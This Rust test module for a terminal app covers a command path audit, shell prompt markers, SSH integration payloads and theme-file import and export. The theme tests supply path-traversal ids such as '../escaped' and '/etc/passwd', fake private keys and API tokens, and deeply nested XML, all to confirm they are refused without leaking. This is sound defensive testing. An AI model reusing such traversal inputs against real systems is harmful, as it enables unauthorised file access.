    /// Parameter names that mean a path, and the type names that carry one inside.
    ///
    /// Both halves are needed. `pty_spawn` and `thread_start` take a request struct,
    /// so a scan that only looked at parameter names would miss the two commands with
    /// the widest reach while reporting that it had checked everything.
    /// `root` is here because the git commands needed a second path-shaped word: `path`
    /// on those already means a pathspec git bounds itself, and the working tree the
    /// question is *about* is the argument that has to be confined.
    const PATH_SHAPED_PARAMS: &[&str] = &[
        "path",
        "paths",
        "cwd",
        "relative_to",
        "binary",
        "dir",
        "root",
        // Where an export is written. Named here as well as `path` so a later command
        // that takes only a destination cannot slip past the audit — the two export
        // commands happen to take both, which would have hidden the gap.
        "destination",
        // The directories a committed layout names (spec 051, `workspace_layout_dirs`).
        "dirs",
    ];

    /// (type, the field that is a path, where it is declared, relative to the
    /// workspace root).
    ///
    /// The declaration is checked so a renamed field fails here rather than quietly
    /// dropping its command out of the audit — which is the failure this whole test
    /// exists to prevent, arriving through the back door.
    const PATH_CARRYING_TYPES: &[(&str, &str, &str)] = &[
        ("SpawnRequest", "cwd", "crates/tervin-app/src/commands.rs"),
        (
            "ThreadStartRequest",
            "cwd",
            "crates/tervin-app/src/commands.rs",
        ),
        ("Attachment", "path", "crates/agent-runtime/src/runtime.rs"),
        (
            "ConnectionProfile",
            "cwd",
            "crates/session-manager/src/lib.rs",
        ),
        (
            "AgentProfile",
            "binary",
            "crates/agent-runtime/src/profile.rs",
        ),
        (
            "TerminalProfile",
            "cwd",
            "crates/session-manager/src/terminal_profile.rs",
        ),
    ];

    fn workspace_root() -> PathBuf {
        // CARGO_MANIFEST_DIR is crates/tervin-app, so the workspace is two levels up.
        PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .parent()
            .and_then(Path::parent)
            .expect("the manifest directory has no grandparent")
            .to_path_buf()
    }

    fn source_of_this_module() -> (PathBuf, String) {
        let path = workspace_root().join("crates/tervin-app/src/commands.rs");
        let text = std::fs::read_to_string(&path).unwrap_or_else(|e| panic!("{path:?}: {e}"));
        (path, text)
    }

    /// The `//!` block at the top of the file.
    fn module_header(source: &str) -> String {
        source
            .lines()
            .take_while(|line| line.starts_with("//!") || line.is_empty())
            .collect::<Vec<_>>()
            .join("\n")
    }

    /// From `open` to its matching close, brace- or paren-balanced.
    ///
    /// A parameter list is not scannable to the next `)`: `Vec<(String, String)>` is a
    /// real parameter type in this file and would end the signature early.
    fn balanced(text: &str, from: usize, open: char, close: char) -> Option<&str> {
        let mut depth = 0usize;
        for (offset, ch) in text[from..].char_indices() {
            if ch == open {
                depth += 1;
            } else if ch == close {
                depth -= 1;
                if depth == 0 {
                    return Some(&text[from..from + offset + close.len_utf8()]);
                }
            }
        }
        None
    }

    /// Every `#[tauri::command]` in this file, as (name, parameter list).
    ///
    /// The signature is found by its line beginning `pub fn` or `pub async fn` rather
    /// than by the next `fn `, because `block_output` carries a doc comment *between*
    /// its attribute and its signature and a comment is free to contain any word.
    fn commands_with_signatures(source: &str) -> Vec<(String, String)> {
        let mut out = Vec::new();
        for (index, _) in source.match_indices("#[tauri::command]") {
            let rest = &source[index..];
            let Some(signature) = rest
                .match_indices("\npub ")
                .map(|(at, _)| at + 1)
                .find(|&at| {
                    rest[at..].starts_with("pub fn ") || rest[at..].starts_with("pub async fn ")
                })
                .map(|at| &rest[at..])
            else {
                continue;
            };
            let Some(fn_at) = signature.find("fn ") else {
                continue;
            };
            let after = &signature[fn_at + 3..];
            let Some(paren) = after.find('(') else {
                continue;
            };
            let name = after[..paren].trim().to_string();
            let Some(params) = balanced(after, paren, '(', ')') else {
                continue;
            };
            out.push((name, params.to_string()));
        }
        out
    }

    /// Identifiers in `text`, so `path` does not match `path_complete` or `pathspec`.
    fn identifiers(text: &str) -> Vec<&str> {
        text.split(|c: char| !c.is_alphanumeric() && c != '_')
            .filter(|t| !t.is_empty())
            .collect()
    }

    #[test]
    fn the_path_audit_names_every_command_that_takes_one() {
        let (path, source) = source_of_this_module();
        let header = module_header(&source);
        // The header is a third of this file's documentation; if the scan for it
        // breaks, every assertion below passes for the wrong reason.
        assert!(
            header.contains("Every path the webview hands Rust"),
            "the module header scan is broken: {} lines found in {}",
            header.lines().count(),
            path.display()
        );

        let commands = commands_with_signatures(&source);
        // Registered commands are counted in `ui/src/lib/ipc.registered.test.ts`; this
        // only needs to know the scan found the surface rather than a handful of it.
        assert!(
            commands.len() > 60,
            "the command scan is broken: it found {} commands in {}",
            commands.len(),
            path.display()
        );

        let mut takes_a_path: Vec<&str> = Vec::new();
        for (name, params) in &commands {
            let tokens = identifiers(params);
            let by_name = tokens.iter().any(|t| PATH_SHAPED_PARAMS.contains(t));
            let by_type = PATH_CARRYING_TYPES
                .iter()
                .any(|(ty, ..)| tokens.contains(ty));
            if by_name || by_type {
                takes_a_path.push(name.as_str());
            }
        }
        assert!(
            takes_a_path.len() > 10,
            "the path-parameter scan is broken: it flagged {takes_a_path:?}"
        );

        let missing: Vec<&&str> = takes_a_path
            .iter()
            .filter(|name| !header.contains(&format!("[`{name}`]")))
            .collect();
        assert!(
            missing.is_empty(),
            "these commands take a path from the UI and are not named in the audit at \
             the top of {}: {missing:?}",
            path.display()
        );
    }

    #[test]
    fn every_path_carrying_request_type_still_carries_the_field_the_audit_scans_for() {
        for (ty, field, file) in PATH_CARRYING_TYPES {
            let path = workspace_root().join(file);
            let source = std::fs::read_to_string(&path).unwrap_or_else(|e| panic!("{path:?}: {e}"));
            let declaration = ["pub struct ", "pub enum "]
                .iter()
                .find_map(|kw| source.find(&format!("{kw}{ty}")))
                .unwrap_or_else(|| panic!("{ty} is no longer declared in {}", path.display()));
            let brace = source[declaration..]
                .find('{')
                .map(|at| declaration + at)
                .unwrap_or_else(|| panic!("{ty} has no body in {}", path.display()));
            let body = balanced(&source, brace, '{', '}')
                .unwrap_or_else(|| panic!("{ty}'s body is unterminated in {}", path.display()));

            assert!(
                body.contains(&format!("{field}:")),
                "{ty} no longer has a `{field}` field, so the path audit in commands.rs \
                 is scanning for something that is not there any more ({})",
                path.display()
            );
        }
    }

    #[test]
    fn every_function_the_audit_links_to_exists() {
        // A rename leaves the audit describing a command by a name nothing answers to,
        // which reads as a rule that is still in force.
        let (path, source) = source_of_this_module();
        let header = module_header(&source);

        let mut linked: Vec<&str> = Vec::new();
        let mut rest = header.as_str();
        while let Some(at) = rest.find("[`") {
            rest = &rest[at + 2..];
            let Some(end) = rest.find("`]") else { break };
            linked.push(&rest[..end]);
            rest = &rest[end + 2..];
        }
        assert!(
            linked.len() > 15,
            "the intra-doc link scan is broken: it found {linked:?}"
        );

        for name in linked {
            assert!(
                source.contains(&format!("fn {name}(")),
                "the audit at the top of {} links to `{name}`, which is not a function \
                 in this file",
                path.display()
            );
        }
    }

    /// The whole OSC 133 vocabulary plus the two other markers a prompt sits between,
    /// written by a real `/bin/sh` on a real PTY.
    ///
    /// Split by a `sleep` rather than by a chunk boundary the test hopes for. The pump
    /// coalesces on a 6ms window, so a second of silence guarantees the five markers
    /// before it and the one after it arrive as separate chunks.
    ///
    /// `printf` writes the real escape bytes; the shell's echo of the command line
    /// carries the characters `\033` as four literal characters and no escape at all,
    /// so the echo cannot contribute a marker.
    const MARKER_SCRIPT: &str = "printf '\\033]133;A\\a'; \
         printf '\\033]7;file://localhost/tmp\\a'; \
         printf '\\033]0;a title\\a'; \
         printf '\\033]133;C\\a'; \
         printf '\\033]133;D;0\\a'; \
         sleep 1; \
         printf '\\033]133;B\\a'";

    #[test]
    fn the_prompt_marker_reaches_the_renderer_in_the_bytes_the_shell_wrote() {
        use std::sync::mpsc;
        use terminal_core::{PtySession, ShellSignal};

        let pane = PaneId::new();
        let config = PtyConfig::command(
            pane.clone(),
            "/bin/sh",
            vec!["-c".to_string(), MARKER_SCRIPT.to_string()],
            Some(std::env::temp_dir().display().to_string()),
        );

        let (tx, rx) = mpsc::channel::<PtyEvent>();
        let session = PtySession::spawn(
            config,
            Arc::new(move |event| {
                let _ = tx.send(event);
            }),
        )
        .expect("could not open a pty");

        // Comfortably past the script's own second of sleep. Only reached when the
        // child never exits, which is a broken test rather than a slow machine.
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
        let mut seen: Vec<ShellSignal> = Vec::new();
        // Every byte the renderer would have been sent, in order, because that is the
        // stream the claim is about.
        let mut forwarded: Vec<u8> = Vec::new();

        while std::time::Instant::now() < deadline {
            match rx.recv_timeout(std::time::Duration::from_millis(200)) {
                Ok(PtyEvent::Chunk(chunk)) => {
                    // Exactly what the sink hands `on_output`, and nothing derived from
                    // it: a test that asserted on a re-encoding would not be asserting
                    // that the bytes were forwarded verbatim.
                    forwarded.extend_from_slice(&chunk.bytes);
                    seen.extend(chunk.signals.iter().map(|s| s.signal.clone()));
                }
                // The claim here is about a marker's position in the bytes, which a
                // termios transition carries none of.
                Ok(PtyEvent::SecureInput { .. }) => {}
                Ok(PtyEvent::Exited { .. }) => break,
                Err(mpsc::RecvTimeoutError::Timeout) => continue,
                Err(mpsc::RecvTimeoutError::Disconnected) => break,
            }
        }
        let _ = session.kill();

        // Without this the rest is vacuous: five other markers have to have gone
        // through the same scanner for its non-destructiveness to mean anything.
        for expected in [
            ShellSignal::PromptStart,
            ShellSignal::CommandExecuted,
            ShellSignal::CommandFinished { exit_code: Some(0) },
            ShellSignal::Title {
                title: "a title".to_string(),
            },
        ] {
            assert!(
                seen.contains(&expected),
                "the shell never produced {expected:?}; seen: {seen:?}"
            );
        }
        assert!(
            seen.iter().any(|s| matches!(s, ShellSignal::Cwd { .. })),
            "the shell never produced an OSC 7; seen: {seen:?}"
        );
        assert!(
            seen.contains(&ShellSignal::PromptEnd),
            "the shell never produced OSC 133;B; seen: {seen:?}"
        );

        // The claim. `TerminalPane.tsx` finds the prompt column by registering an OSC
        // handler with xterm, so the marker has to survive the scanner and reach the
        // renderer as the shell wrote it. A scanner that consumed what it recognised
        // would leave every assertion above passing and `currentLine` answering null
        // for the life of every pane — the feature gone, and nothing red.
        let has = |needle: &[u8]| {
            forwarded
                .windows(needle.len())
                .any(|window| window == needle)
        };
        assert!(
            has(b"\x1b]133;B\x07"),
            "the prompt marker did not reach the renderer; the OSC scanner is no longer \
             non-destructive and the pane can no longer find the prompt column"
        );
        // The rest of the vocabulary, for the same reason one step out: the scanner
        // reads all of these, and any of them being swallowed is the same bug.
        for marker in [
            &b"\x1b]133;A\x07"[..],
            b"\x1b]133;C\x07",
            b"\x1b]133;D;0\x07",
            b"\x1b]0;a title\x07",
        ] {
            assert!(
                has(marker),
                "{} did not reach the renderer",
                String::from_utf8_lossy(marker).escape_debug()
            );
        }
    }

    #[test]
    fn a_pane_running_ssh_is_not_told_that_tervin_lacks_a_hook_for_its_shell() {
        // The note this replaces did not exist: `pty_spawn` returned `None` for every
        // managed command, and `TerminalPane` filled the silence with "Tervin has no
        // shell hook for this shell" — which over `ssh` is wrong about both halves.
        // There is a hook for zsh, and the shell being described is on another machine.
        let note = managed_command_note("ssh");

        assert!(
            note.contains("`ssh`"),
            "the note does not say what was run: {note}"
        );
        assert!(
            !note.contains("no shell hook"),
            "a pane running a command is still being told Tervin has no hook: {note}"
        );
        // And it stops short of the claim it is not in a position to make. Whether
        // Blocks form on the far side is settled by a mark arriving, not here.
        assert!(
            !note.contains("will not be captured"),
            "the note decides an outcome it cannot observe: {note}"
        );
    }

    /// What a pane's integration state looks like by the time the UI sees it.
    ///
    /// The claims are about the boundary rather than the state machine — the
    /// builder's own tests own that — and the boundary is where a name from a
    /// command line could quietly become a name for a machine.
    mod integration_events {
        use super::*;
        use block_engine::{NestedEnvironment, NestedKind};

        fn ssh_to(alias: &str) -> NestedEnvironment {
            NestedEnvironment {
                kind: NestedKind::Ssh,
                target: Some(alias.to_string()),
                shell: None,
            }
        }

        /// A config that names one host, parsed from text rather than read from the
        /// machine running the test.
        fn config() -> session_manager::SshConfig {
            session_manager::SshConfig::parse_str(
                "Host build-server\n  HostName 10.0.0.5\n  User deploy\n",
            )
        }

        fn payload(state: &PaneIntegration) -> serde_json::Value {
            integration_payload_with(&PaneId::new(), state, |alias| {
                config().get(alias).map(|host| host.target())
            })
        }

        #[test]
        fn a_host_named_only_by_a_command_line_never_reaches_the_ui_as_a_host() {
            // The whole reason these are different fields. `ssh buidl-server` — with
            // the typo — is a machine that was never contacted, and if a pane could
            // report it as its host then a Block, a clipboard grant and the status
            // rail would all name it.
            let event = payload(&PaneIntegration::Unreported {
                env: ssh_to("build-server"),
                command: "ssh build-server".to_string(),
            });

            assert_eq!(event["state"], "unreported");
            assert_eq!(event["kind"], "ssh");
            assert_eq!(event["target"], "build-server");
            assert!(
                event.get("host").is_none(),
                "a command line's destination was published as the pane's host: {event}"
            );
        }

        #[test]
        fn an_alias_is_expanded_from_the_config_only_when_the_config_names_it() {
            let known = payload(&PaneIntegration::Entered {
                env: ssh_to("build-server"),
                command: "ssh build-server".to_string(),
            });
            assert_eq!(known["state"], "entered");
            // What `ssh build-server` would connect to, said by the user's own file
            // and labelled as coming from it.
            assert_eq!(known["configuredTarget"], "deploy@10.0.0.5");
            // And the typed token is still there, unreplaced: it is what the person
            // will recognise, and what they would have to correct.
            assert_eq!(known["target"], "build-server");

            let unknown = payload(&PaneIntegration::Entered {
                env: ssh_to("staging"),
                command: "ssh staging".to_string(),
            });
            assert!(
                unknown["configuredTarget"].is_null(),
                "an expansion was invented for a host the config does not name: {unknown}"
            );
        }

        #[test]
        fn a_pane_that_is_reporting_names_the_machine_a_shell_told_it_about() {
            let event = payload(&PaneIntegration::Reporting {
                host: "build-server-07".to_string(),
            });
            assert_eq!(event["state"], "reporting");
            assert_eq!(event["host"], "build-server-07");
            // Nothing from a command line survives into this state: the pane can see
            // again, and what it can see is all it says.
            assert!(event.get("target").is_none(), "{event}");
            assert!(event.get("command").is_none(), "{event}");
        }

        #[test]
        fn a_container_shell_is_reported_without_ever_asking_the_ssh_config() {
            // `docker exec -it api sh` names a container. Resolving that through
            // `~/.ssh/config` would be reading the wrong file for the wrong name, and
            // any answer it produced would be a coincidence.
            let event = integration_payload_with(
                &PaneId::new(),
                &PaneIntegration::Unreported {
                    env: NestedEnvironment {
                        kind: NestedKind::Container,
                        target: Some("build-server".to_string()),
                        shell: Some("sh".to_string()),
                    },
                    command: "docker exec -it build-server sh".to_string(),
                },
                |_| panic!("the SSH config was consulted for a container"),
            );
            assert_eq!(event["kind"], "container");
            assert_eq!(event["shell"], "sh");
            assert!(event["configuredTarget"].is_null());
        }
    }

    /// Which local shell launches Tervin injects its hook into.
    ///
    /// `injectable_launch` decides before anything starts: an ordinary interactive shell
    /// is injected into like any other; a shell asked to run one command and exit is left
    /// alone, because there is no prompt for a hook to bracket; and a program that is not
    /// a shell at all (`ssh`, `tmux`, an agent CLI) is never rewritten to look like one.
    mod injection_choice {
        use super::*;

        fn argv(line: &str) -> Vec<String> {
            line.split_whitespace().map(str::to_string).collect()
        }

        #[test]
        fn a_shell_opened_from_connections_is_injected_into_like_any_other_shell() {
            // The pane whose status rail said "no Blocks" with the tooltip "it was
            // opened to run `/bin/zsh`, not a shell on this machine" — untrue twice
            // over, and it pointed the user at a remote that does not exist while the
            // real cause was Tervin declining to inject.
            for line in [
                "/bin/zsh",
                "/bin/zsh -l",
                "/opt/homebrew/bin/fish",
                "bash -l",
            ] {
                assert!(
                    injectable_launch(&Some(argv(line)[0].clone()), &argv(line)),
                    "{line} was treated as a managed command"
                );
            }
            // The ordinary login shell, which names no program at all.
            assert!(injectable_launch(&None, &argv("/bin/zsh -l")));
        }

        #[test]
        fn a_shell_that_runs_one_command_is_not_made_interactive_to_inject_into_it() {
            // Injection adds `--init-file` and `-i`. A pane opened to run `bash -c
            // 'make deploy'` has to stay non-interactive: it runs one thing and exits,
            // and there is no prompt for a hook to bracket anyway.
            for line in ["bash -c make", "sh deploy.sh", "zsh -lc cargo"] {
                assert!(
                    !injectable_launch(&Some(argv(line)[0].clone()), &argv(line)),
                    "{line} would have been made interactive"
                );
            }
        }

        #[test]
        fn a_program_that_is_not_a_shell_is_never_a_launch_to_rewrite() {
            // Belt and braces: `Shell::detect` already answers `None` for these, and
            // this is the second half of the same refusal. `ssh` in particular must
            // reach the arm that says what Tervin did rather than one that reconfigures
            // someone else's program.
            for line in ["ssh -t build-server", "tmux new-session", "claude"] {
                assert!(!injectable_launch(
                    &Some(argv(line)[0].clone()),
                    &argv(line)
                ));
            }
        }
    }

    // ------------------------------------------------------------------ themes
    //
    // Real files in a real temporary directory, for the reason the whole suite works
    // that way: what is under test here is what happens when bytes reach the disk and
    // come back, and a stubbed filesystem would assert the two functions agree with
    // each other rather than with the machine.

    /// A palette document of the shape the editor writes, with `id` substituted.
    ///
    /// Hand-built, and so not evidence about the real format — this said `appearance`
    /// and `surface` for as long as [`looks_like_a_theme`] did, which is why the two
    /// agreed with each other for a whole release while agreeing with the exporter
    /// neither. [`the_palette_this_build_exports_is_one_the_import_gate_accepts`] is the
    /// test that reads real exported bytes; this one is for the cases that need an id
    /// substituted into a document and do not care what else is in it.
    fn theme_document(id: &str) -> String {
        format!(
            r##"{{
  "id": "{id}",
  "name": "Test",
  "note": "For a test.",
  "drawnFor": "dark",
  "foreground": "#E5E8E5",
  "cursor": "#68AEA5",
  "ansi": {{ "black": "#141514", "red": "#D77D79" }}
}}
"##
        )
    }

    /// A fused theme document, as written before spec 20.4 split chrome from palette.
    ///
    /// Still a file on somebody's disk, and `bringForwardStoredTheme` in
    /// `ui/src/design/themes.ts` still reads one — so the gate has to let it through, or
    /// the migration path the UI carefully implements is one no file can reach.
    fn fused_theme_document(id: &str) -> String {
        format!(
            r##"{{
  "id": "{id}",
  "name": "Test",
  "appearance": "dark",
  "note": "For a test.",
  "surface": {{ "bg": "#141514", "ink": "#E5E8E5", "terminalFg": "#E5E8E5", "cursor": "#68AEA5" }},
  "ansi": {{ "black": "#141514", "red": "#D77D79" }}
}}
"##
        )
    }

    /// The committed bytes of a real export, written by `paletteFileText`.
    ///
    /// The same arrangement as `the_readership_table_matches_the_committed_fixture` in
    /// `agent-runtime`: a file two languages both pin, because the thing being asserted
    /// is that they agree and neither can run the other. `theme-file.test.ts` regenerates
    /// it under `TERVIN_WRITE_PALETTE_FIXTURE=1`.
    fn exported_palette_fixture() -> String {
        let path = Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("../../ui/src/design/exported-palette.fixture.json");
        std::fs::read_to_string(&path).unwrap_or_else(|e| {
            panic!(
                "could not read {}: {e}. It is written by theme-file.test.ts under \
                 TERVIN_WRITE_PALETTE_FIXTURE=1",
                path.display()
            )
        })
    }

    #[test]
    fn the_palette_this_build_exports_is_one_the_import_gate_accepts() {
        // The bug this is written against: spec 20.4 dropped `appearance` and `surface`
        // from the exporter and left `looks_like_a_theme` requiring both, so Export to
        // file wrote a file that Import from file then refused as "JSON, but not a
        // theme". Export succeeded, import failed, and there was no way to get a palette
        // back off disk. Neither suite could see it — the TypeScript tests read the file
        // back through `readPaletteFile` without crossing this gate, and the Rust test
        // here built its own document by hand in the shape the gate happened to want.
        //
        // Real bytes from the real writer, through the real disk, both ways.
        let dir = tempfile::TempDir::new().unwrap();
        let themes = scratch(&dir).join("themes");
        let exported = exported_palette_fixture();

        let written = write_theme_file(&themes, &exported).expect("the export should succeed");
        let read = read_theme_file(&written).expect(
            "a palette this build wrote was refused by its own import gate: \
             looks_like_a_theme and ui/src/design/theme-file.ts disagree about the format",
        );
        assert_eq!(read, exported, "the palette changed on the way through");
    }

    #[test]
    fn a_palette_written_before_the_chrome_split_still_gets_through_the_gate() {
        // The other direction, and the reason the gate names no version-specific field.
        // The UI brings a fused theme forward and tells the user what was dropped; that
        // code is unreachable if the file cannot be read in the first place.
        let dir = tempfile::TempDir::new().unwrap();
        let themes = scratch(&dir).join("themes");

        let written = write_theme_file(&themes, &fused_theme_document("midnight-fused"))
            .expect("the export should succeed");
        read_theme_file(&written).expect("a pre-20.4 theme file was refused");
    }

    #[test]
    fn an_exported_theme_reads_back_exactly_as_it_was_written() {
        let dir = tempfile::TempDir::new().unwrap();
        let themes = scratch(&dir).join("themes");
        let document = theme_document("midnight-2");

        let written = write_theme_file(&themes, &document).expect("the export should succeed");
        assert_eq!(
            written.file_name().unwrap(),
            "midnight-2.json",
            "the file is named after the theme's id, which is how the editor finds it again"
        );

        let read = read_theme_file(&written).expect("the import should succeed");
        assert_eq!(
            read, document,
            "a theme that changed on the way through would come back as a different theme"
        );
    }

    #[test]
    fn a_theme_id_that_names_a_directory_is_refused_before_anything_is_written() {
        let dir = tempfile::TempDir::new().unwrap();
        let root = scratch(&dir);
        let themes = root.join("themes");

        for id in ["../escaped", "..", "/etc/passwd", "with space", ".hidden"] {
            let error = write_theme_file(&themes, &theme_document(id))
                .err()
                .unwrap_or_else(|| panic!("{id:?} was accepted as a file name"));
            assert_eq!(
                error.code, "bad_theme_id",
                "for id {id:?}: {}",
                error.message
            );
        }

        // Nothing was created anywhere: the id is checked before the directory is, so a
        // refused export does not even leave the folder behind.
        assert!(
            !themes.exists(),
            "a refused export created {}",
            themes.display()
        );
        assert!(
            !root.join("escaped.json").exists(),
            "an export escaped the themes directory"
        );
    }

    #[test]
    fn a_file_that_is_not_a_theme_is_refused_rather_than_returned() {
        let dir = tempfile::TempDir::new().unwrap();
        let root = scratch(&dir);

        // The shapes a mis-click actually produces: something that is not JSON at all,
        // something that is JSON but not a theme, something with the right keys holding
        // the wrong kind of value, and — the case the four name checks exist for — a
        // file that does carry two colour tables and none of the things that would make
        // it a theme.
        let secret = root.join("id_ed25519");
        std::fs::write(&secret, "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNza\n").unwrap();
        let config = root.join("settings.json");
        std::fs::write(&config, r#"{"token": "sk-live-1234", "id": "x"}"#).unwrap();
        let nested = root.join("nested.json");
        std::fs::write(
            &nested,
            r##"{"id":"a","name":"b","appearance":"dark","note":"c","surface":{"bg":{"secret":"x"}},"ansi":{"black":"#000"}}"##,
        )
        .unwrap();

        let unnamed = root.join("palette.json");
        std::fs::write(
            &unnamed,
            r##"{"surface":{"bg":"#000000"},"ansi":{"black":"#000000"}}"##,
        )
        .unwrap();
        let untyped = root.join("untyped.json");
        std::fs::write(
            &untyped,
            r##"{"id":"a","name":"b","appearance":2031,"note":"c","surface":{"bg":"#000000"},"ansi":{"black":"#000000"}}"##,
        )
        .unwrap();

        for path in [&secret, &config, &nested, &unnamed, &untyped] {
            let error = read_theme_file(path)
                .expect_err(&format!("{} was returned as a theme", path.display()));
            assert_eq!(error.code, "not_a_theme", "{}", error.message);
            // The whole point of the refusal: the error carries the path and nothing
            // that was inside the file.
            assert!(
                !error.message.contains("OPENSSH") && !error.message.contains("sk-live-1234"),
                "the refusal quoted the file back: {}",
                error.message
            );
        }
    }

    #[test]
    fn a_ghostty_theme_and_an_itermcolors_scheme_come_through_and_nothing_else_like_them() {
        // #574. The fixtures the editor's readers are tested on, unedited, so the gate and
        // the readers are held to the same published files.
        let dir = tempfile::TempDir::new().unwrap();
        let root = scratch(&dir);
        let design = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../ui/src/design");
        let ghostty = std::fs::read_to_string(design.join("ghostty-dracula.fixture.txt")).unwrap();
        let iterm =
            std::fs::read_to_string(design.join("iterm-dracula.fixture.itermcolors")).unwrap();
        // What comes back is the colours rebuilt, so a comment in a file that passes stays
        // behind (review of #574).
        let commented = [
            (
                "ghostty",
                format!("# private note\n{ghostty}"),
                "palette = 0=#21222c\n",
            ),
            (
                "iterm.itermcolors",
                iterm.replacen("<dict>", "<dict><!-- private note -->", 1),
                "<key>Ansi 0 Color</key>",
            ),
        ];
        for (name, text, kept) in commented {
            let path = root.join(name);
            std::fs::write(&path, text).unwrap();
            let read = read_theme_file(&path).expect(name);
            assert!(read.contains(kept), "{name}: {read}");
            assert!(
                !read.contains("private note"),
                "{name} handed back a comment: {read}"
            );
        }

        let refused = [
            // A whole Ghostty config, and a colour key carrying something that is not one.
            (
                "config",
                "background = #282a36\nfont-size = 14\n".to_string(),
            ),
            ("leaky", "foreground = sk-live-1234\n".to_string()),
            ("env", "TOKEN=sk-live-1234\n".to_string()),
            ("empty", "# nothing\n".to_string()),
            // iTerm2's preferences are a property list as well; one key that is not a colour.
            (
                "prefs.plist",
                iterm.replacen(
                    "<dict>",
                    "<dict><key>Token</key><string>sk-live-1234</string>",
                    1,
                ),
            ),
            (
                "hidden.itermcolors",
                iterm.replacen("<string>sRGB</string>", "<string>sk-live-1234!</string>", 1),
            ),
            // A colour iTerm2 does not name, and one with no components.
            (
                "favourite.itermcolors",
                "<plist version=\"1.0\"><dict><key>sk-live-1234 Color</key><dict>\
                 <key>Red Component</key><real>1</real><key>Green Component</key><real>1</real>\
                 <key>Blue Component</key><real>1</real></dict></dict></plist>"
                    .to_string(),
            ),
            (
                "spaceonly.itermcolors",
                "<plist version=\"1.0\"><dict><key>Background Color</key><dict>\
                 <key>Color Space</key><string>sRGB</string></dict></dict></plist>"
                    .to_string(),
            ),
            // Nesting deeper than a scheme's, refused before it is parsed.
            (
                "deep.itermcolors",
                format!(
                    "<plist>{}{}</plist>",
                    "<array>".repeat(10_000),
                    "</array>".repeat(10_000)
                ),
            ),
            (
                "deepdict.itermcolors",
                format!(
                    "<plist>{}{}</plist>",
                    "<dict>".repeat(3),
                    "</dict>".repeat(3)
                ),
            ),
        ];
        for (name, text) in refused {
            let path = root.join(name);
            std::fs::write(&path, text).unwrap();
            let error = read_theme_file(&path).expect_err(&format!("{name} was returned"));
            assert_eq!(error.code, "not_a_theme", "{}", error.message);
            assert!(!error.message.contains("sk-live"), "{}", error.message);
        }
    }

    #[test]
    fn a_ghostty_config_is_refused_by_the_key_that_is_not_a_colour_and_nothing_else_is_named() {
        // #337: the person is told which line stopped it, as the editor's reader would say.
        let dir = tempfile::TempDir::new().unwrap();
        let root = scratch(&dir);
        let design = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../ui/src/design");
        let ghostty = std::fs::read_to_string(design.join("ghostty-dracula.fixture.txt")).unwrap();
        let config = root.join("config");
        std::fs::write(
            &config,
            format!("{ghostty}font-size = 14\nfont-family = x\n"),
        )
        .unwrap();
        let error = read_theme_file(&config).expect_err("a config was returned");
        assert_eq!(error.code, "not_a_theme");
        assert!(
            error.message.contains("sets font-size,"),
            "{}",
            error.message
        );
        // A key the list does not hold is placed by its line, never repeated (review round 1).
        let token = root.join("token");
        std::fs::write(&token, "background = #282a36\nsk-live-1234 = x\n").unwrap();
        let error = read_theme_file(&token).expect_err("token");
        assert!(error.message.contains("on line 2"), "{}", error.message);

        // A key is named only in a file shaped like a Ghostty one, and a value never is.
        for (name, text) in [
            ("env", "api-token = sk-live-1234\n"),
            ("mixed", "background = #282a36\nAPI_TOKEN = sk-live-1234\n"),
            ("key", "background = #282a36\nsk-live-1234\n"),
            ("value", "background = #282a36\nfont-size = sk-live-1234\n"),
            ("token-map", "background = #282a36\nsk-live-1234 = x\n"),
        ] {
            let path = root.join(name);
            std::fs::write(&path, text).unwrap();
            let error = read_theme_file(&path).expect_err(name);
            assert!(
                !error.message.contains("sk-live"),
                "{name}: {}",
                error.message
            );
            assert!(
                !error.message.contains("api-token"),
                "{name}: {}",
                error.message
            );
        }
    }

    #[test]
    fn a_file_too_large_to_be_a_theme_is_refused_by_its_size() {
        let dir = tempfile::TempDir::new().unwrap();
        let path = scratch(&dir).join("huge.json");
        // Valid JSON of the right shape, and one byte over the cap: the size is what
        // decides, not the contents, so this must fail even though it would parse.
        let padding = "x".repeat(MAX_THEME_FILE as usize);

        std::fs::write(
            &path,
            format!(
                r##"{{"id":"a","name":"b","appearance":"dark","note":"{padding}","surface":{{"bg":"#000"}},"ansi":{{"black":"#000"}}}}"##
            ),
        )
        .unwrap();

        let error = read_theme_file(&path).expect_err("an oversized file was read");
        assert_eq!(error.code, "not_a_theme", "{}", error.message);
        assert!(
            error.message.contains(&MAX_THEME_FILE.to_string()),
            "the refusal should say what the limit is: {}",
            error.message
        );
    }

    #[test]
    fn a_theme_export_replaces_the_file_it_wrote_last_time() {
        // Editing a theme and exporting it again must not leave two files claiming the
        // same id, because the id is what the registry keys on.
        let dir = tempfile::TempDir::new().unwrap();
        let themes = scratch(&dir).join("themes");

        let first = write_theme_file(&themes, &theme_document("edited")).unwrap();
        let second = write_theme_file(
            &themes,
            &theme_document("edited").replace("For a test.", "Edited."),
        )
        .unwrap();

        assert_eq!(first, second, "the same id must write the same file");
        assert!(
            read_theme_file(&second).unwrap().contains("Edited."),
            "the second export did not replace the first"
        );
        assert_eq!(
            std::fs::read_dir(&themes).unwrap().count(),
            1,
            "the themes directory holds one file per id"
        );
    }

    /// A project with a `.tervin/` in it, written to a real directory.
    ///
    /// Real files rather than a constructed `Workspace`: what is under test is the
    /// payload the panel draws, and every awkward part of it — a path made relative to
    /// `.tervin/`, a parser's own message, a step's command line — comes from a file
    /// having actually been read.
    fn testbed() -> tempfile::TempDir {
        let dir = tempfile::TempDir::new().expect("a temporary directory");
        let write = |rel: &str, body: &str| {
            let path = dir.path().join(rel);
            std::fs::create_dir_all(path.parent().unwrap()).expect("parent directories");
            std::fs::write(path, body).expect("write the fixture");
        };
        write(
            ".tervin/workflows/release.yaml",
            "name: Cut a release\ndescription: Test, then tag.\nsteps:\n  - name: Test\n    command: cargo test --workspace\n  - command: git tag -a {{version}}\n",
        );
        write(
            ".tervin/workflows/broken.yaml",
            "name: Broken\ncommand: [unclosed\n",
        );
        write(
            ".tervin/commands.toml",
            "[[command]]\nname = \"Tail a service\"\ncommand = \"kubectl logs -f {{service}}\"\n",
        );
        write(".tervin/notebooks/onboarding.md", "# Getting started\n");
        dir
    }

    /// The trigger set a listing is paired with, where the test is not about triggers.
    ///
